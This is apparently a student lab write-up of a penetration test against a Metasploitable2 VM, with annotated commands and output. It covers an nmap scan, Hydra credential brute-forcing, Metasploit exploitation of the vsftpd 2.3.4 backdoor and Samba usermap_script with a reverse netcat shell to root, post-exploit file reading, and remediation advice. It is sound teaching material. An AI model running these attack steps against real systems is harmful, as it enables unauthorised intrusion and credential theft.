Detailed Command Log --- Purpose, Explanation & Analysis
======================================================

> **Scope & legal notice:** All commands and tests described below were executed against an intentionally vulnerable Metasploitable2 virtual machine in an isolated lab environment. Do **not** run these against systems you do not own or have explicit authorization to test.

* * * * *

1\. Network Reachability & Host Discovery
-----------------------------------------

### Command

`ping 192.168.1.3`

### Purpose

Verify that the target host (Metasploitable2) is reachable on the network and measure basic latency. This is the simplest connectivity test and should be used before any further active scanning. If `ping` fails, consider network configuration issues, the host being down, or ICMP being filtered.

### Expected output & interpretation

-   `64 bytes from 192.168.1.3` → Host is up and reachable.

-   No reply → Host may be down or blocking ICMP; continue with TCP scans if needed.

* * * * *

2\. Service Discovery & Version Detection
-----------------------------------------

### Command

`nmap -sV -p 1-1000 192.168.1.3`

### Purpose

Perform a TCP port scan of ports 1--1000 with service/version detection (`-sV`). This identifies open services and attempts to determine software and version numbers from banners. Version information is crucial for matching services to known vulnerabilities and selecting appropriate exploit modules.

### Breakdown of options

-   `-sV`: probe open ports to determine service/version.

-   `-p 1-1000`: limit to the most common lower-range ports (faster than scanning all 65535 ports).

### Output (selected lines) and professional interpretation

`21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1
23/tcp  open  telnet      Linux telnetd
80/tcp  open  http        Apache httpd 2.2.8
139/445 open  netbios-ssn Samba smbd 3.X - 4.X
512/513 open  exec/login  netkit-rsh / rlogind`

-   **Port 21 --- vsftpd 2.3.4**: This exact version is historically backdoored (vsftpd 2.3.4 backdoor). A well-known Metasploit exploit targets this precise version; therefore it's a high-priority lead for exploitation.

-   **Port 22 --- OpenSSH 4.7p1**: Older SSH versions may contain weaknesses, but SSH usually requires valid credentials; credential attacks or private key access are common paths.

-   **Port 23 --- Telnet (cleartext)**: Presence of telnet indicates insecure remote login; credentials, if present or weak, can be captured/used easily as text.

-   **Ports 139 / 445 --- Samba**: Samba often exposes file shares and, historically, RCE vulnerabilities. Enumerate shares and check for writable shares.

-   **Ports 512/513 --- rsh / rlogin**: Deprecated remote login services that do not encrypt traffic --- indicative of intentionally vulnerable configuration.

### Security implication

Record all service versions. Services with known vulnerable versions should be prioritized for controlled exploitation in a lab environment.

* * * * *

3\. Service Interaction --- Manual Login Attempts
-----------------------------------------------

### Commands

`ssh msfadmin@192.168.1.3
telnet 192.168.1.3`

### Purpose

Interact manually with services to:

-   Confirm service behavior and banners.

-   Test default/weak credentials (Metasploitable intentionally includes weak/loggable credentials like `msfadmin/msfadmin`).

-   Capture interactive evidence (login success, last login timestamps).

### Interpretation of telnet output

When you connected with `telnet` you saw the Metasploitable banner:

`Warning: Never expose this VM to an untrusted network!
Login with msfadmin/msfadmin to get started`

-   This confirms that the environment intentionally exposes a default account `msfadmin` that can be used to demonstrate weaknesses.

-   Telnet transmits credentials in plaintext --- in real environments, this is a critical security risk.

* * * * *

4\. Credential Brute-Forcing (Hydra)
------------------------------------

### Commands

`hydra -L demo.txt -P demo.txt 192.168.1.3 ftp -t 4
hydra -L demo.txt -P demo.txt 192.168.1.3 telnet -t 4`

### Purpose

Run an automated, dictionary-based credential brute-force against FTP and Telnet services using THC-Hydra. `demo.txt` in your test likely contained a short list of common usernames and passwords for demonstration.

### Hydra flags explained

-   `-L demo.txt`: file containing usernames (one per line).

-   `-P demo.txt`: file containing passwords (one per line).

-   `-t 4`: number of parallel tasks/threads (increases attack speed).

-   `ftp`, `telnet`: specify the service/protocol to target.

### Results & analysis

-   **FTP result**:

    `login: msfadmin password: msfadmin
    login: user password: user`

    Hydra found valid credential pairs. Evidence that weak/default credentials are present and can be discovered quickly.

-   **Telnet result**:

    `0 valid password found`

    The telnet brute force returned no valid credentials from your list (possible reasons: different credentials required, account lockout, or Hydra's telnet module being less reliable).

### Security implication

-   Successful credential discovery for FTP demonstrates account compromise risk. In real systems, enforce strong passwords, lockout policies, and multifactor authentication.

* * * * *

5\. Interactive Shell Evidence
------------------------------

### Command (Telnet result excerpt)

You logged in via telnet as `msfadmin` successfully:

`metasploitable login: msfadmin
Password:
Last login: Sun Nov 16 ...
Linux metasploitable ...`

### Purpose & significance

-   Direct proof of interactive access using known credentials.

-   Use this evidence in the report screenshots/evidence folder (timestamped terminal output showing successful login).

* * * * *

6\. Metasploit Exploitation --- vsftpd 2.3.4 Backdoor
---------------------------------------------------

### Sequence of commands

`msfconsole
search vsftpd exploit
use 0
options
set RHOSTS 192.168.1.3
run`

### Step-by-step purpose & explanation

-   `msfconsole`\
    Launches Metasploit Framework console --- the primary interface to modules, payloads, and listeners.

-   `search vsftpd exploit`\
    Query Metasploit's module database for modules related to `vsftpd`. You identified `exploit/unix/ftp/vsftpd_234_backdoor` (index 0).

-   `use 0`\
    Loads the selected module into the console context. Metasploit defaults the payload to `cmd/unix/interact` if not set.

-   `options`\
    Display module-specific parameters such as `RHOSTS`, `RPORT`, and any exploit-specific settings. Always review options before execution to avoid misconfiguration.

-   `set RHOSTS 192.168.1.3`\
    Configure the module to target the Metasploitable2 host.

-   `run`\
    Execute the exploit against the configured target(s).

### What happened (interpreting the output)

`[*] 192.168.1.3:21 - Banner: 220 (vsFTPd 2.3.4)
[+] 192.168.1.3:21 - Backdoor service has been spawned, handling...
[+] 192.168.1.3:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
Command shell session 1 opened (192.168.1.4:33517 -> 192.168.1.3:6200)`

-   The exploit triggered a backdoor implanted in vsftpd 2.3.4 which spawns a remote shell. The exploit indicates `UID: uid=0(root)` meaning the shell is running with root privileges --- this is a full compromise at the highest privilege level.

-   `Command shell session 1 opened` --- Metasploit created a session object representing your remote command shell.

### Security implication

vsftpd 2.3.4's backdoor is a severe vulnerability: unauthenticated remote command execution leading to root shell. Production systems must be patched/updated immediately and untrusted services removed or firewalled.

* * * * *

7\. Post-exploit Interaction --- Evidence Collection
--------------------------------------------------

### Commands executed in the session

Inside the session you ran:

`whoami
ls
cd home
cd msfadmin
cat demo.txt`

### Purpose & what each command shows

-   `whoami` → confirms current user context (`root`) --- proves privilege level.

-   `ls` → listing of root directory showing typical filesystem layout and files.

-   `cd home && cd msfadmin` → demonstrates access to a user folder (msfadmin).

-   `cat demo.txt` → reveals contents of a local file containing example credentials --- direct evidence of sensitive files and weak credential use.

### Example of evidence you collected

File `demo.txt` contained:

`admin
admin123
meta123
msfadmin
loveyou123
user
password
saketh
saketh1141`

-   This demonstrates existence of weak and default credentials in the target environment --- valuable proof to include in your report.

* * * * *

8\. Backgrounding Sessions & Session Management
-----------------------------------------------

### Commands

From the console:

`^Z            # Ctrl+Z pressed in msfconsole interactive session
background    # or when prompted choose 'y' to background
sessions
sessions -i 1
sessions -K 1
sessions -K`

### Purpose & explanation

-   **Backgrounding (`CTRL+Z` then `y`)**: Puts the interactive session into the background while keeping it alive, allowing you to return to the msfconsole prompt and run other modules or start listeners.

-   **`sessions`**: list all active sessions (shows session id, type, source/destination).

-   **`sessions -i <id>`**: interact with the specified session (bring it to foreground).

-   **`sessions -K <id>`**: terminate (kill) a specific session --- useful for cleanup.

-   **`sessions -K`**: terminate all sessions.

### Why document session management

For reproducibility and audit trails, record session IDs and timestamps. Always properly close sessions to avoid leaving active shells.

* * * * *

9\. Additional Exploitation --- Samba usermap_script (multi/samba/usermap_script)
-------------------------------------------------------------------------------

### Commands & purpose

`search multi samba user
use 2
options
set RHOSTS 192.168.1.3
run`

-   `search multi samba user` returned `exploit/multi/samba/usermap_script`, a historical module that abuses Samba username map script configuration to execute commands.

-   `use 2` loads the module (Metasploit preselected a default payload `cmd/unix/reverse_netcat`).

-   `options` shows payload options; for `reverse_netcat` you must set `LHOST` and `LPORT` so the target connects back to your listener.

-   `set RHOSTS 192.168.1.3` configures the target.

-   `run` executes the exploit.

### What happened (interpreting the output)

`[*] Started reverse TCP handler on 192.168.1.4:4444
[*] Command shell session 2 opened (192.168.1.4:4444 -> 192.168.1.3:42078)
whoami
root`

-   The module started a reverse TCP handler (Metasploit listening on your Kali machine).

-   The target executed a payload that made a reverse connection back to your handler, creating `session 2`.

-   `whoami` returned `root`, again demonstrating privilege escalation/full compromise via this path.

### Security implication

Samba misconfigurations or older vulnerable versions can allow remote code execution. This emphasizes the need to update Samba, enforce least privilege configuration, and restrict SMB access via network segmentation.

* * * * *

10\. Reverse Shell vs Bind Shell --- Clarification
------------------------------------------------

-   **Reverse shell (reverse TCP)**: The target connects back to the attacker's listening port. Advantages: bypasses firewalls that block incoming connections to the target, commonly used by Metasploit payloads (you configured an LHOST on your Kali VM and the target connected back).

-   **Bind shell**: The target listens on a port and the attacker connects to it. Easier to detect and block with firewalls when inbound traffic to the target is restricted.

You used both patterns: vsftpd spawned a backdoor/bind-like connection (module handled it) and the Samba module used a reverse handler (Metasploit listener).

* * * * *

11\. Evidence & Logging --- What to save for your report
------------------------------------------------------

For academic submission, include the following artifacts:

1.  **Nmap output** (timestamped) --- raw and annotated with interpretation.

2.  **Hydra output** --- show successful credentials discovered (screenshot + raw output).

3.  **Telnet/SSH login screenshot** --- show interactive banner and login success.

4.  **Metasploit console logs** --- search, module options, exploit run and `Command shell session X opened` messages.

5.  **Session output** --- `whoami`, `uname -a`, `cat demo.txt` etc. saved to files in `/evidence` folder.

6.  **Command history** (`history` output or `commands.txt`) --- for reproducibility.

7.  **Screenshots** of important steps (nmap, hydra, msfconsole, interactive shell, file contents).

8.  **A short video clip or GIF** of exploit success (optional but useful for demonstrations).

* * * * *

12\. Cleanup & Responsible Testing
----------------------------------

### Commands (examples)

`sessions -K        # kill all sessions
# If you created any files on the target as part of testing, remove them (with caution)
rm /tmp/yourfile
# On the attacker VM, remove sensitive logs if necessary and revert VM snapshot`

### Purpose

Always clean up after tests and revert the target VM to a clean snapshot. This prevents unintended persistence of shells, avoids accidental lateral movement in shared lab networks, and ensures the VM remains in its baseline state for future tests.

* * * * *

13\. Remediation Recommendations (Actionable & Prioritized)
-----------------------------------------------------------

1.  **Patch**: Upgrade vsftpd, Samba, OpenSSH, Apache, BIND, and other services to supported, patched versions.

2.  **Remove/Disable insecure services**: Disable Telnet, rsh, rlogin, and other legacy services; use SSH with strict key-based authentication.

3.  **Network segmentation & firewall rules**: Restrict access to management services to trusted subnets; block unnecessary ports at perimeter/firewalls.

4.  **Account hygiene**: Remove default/demo accounts; enforce strong password policies and MFA for privileged accounts.

5.  **Monitoring & detection**: Deploy host/network IDS rules to detect known exploit signatures, brute-force attempts, and unusual reverse connections. Log forwarding to SIEM for alerting.

6.  **Configuration hardening**: Apply CIS/OS hardening recommendations for Linux and network services; disable unnecessary modules; use least privilege for Samba shares.

7.  **Regular vulnerability scans**: Incorporate scheduled scanning and patch cycles; verify fixes with follow-up tests.
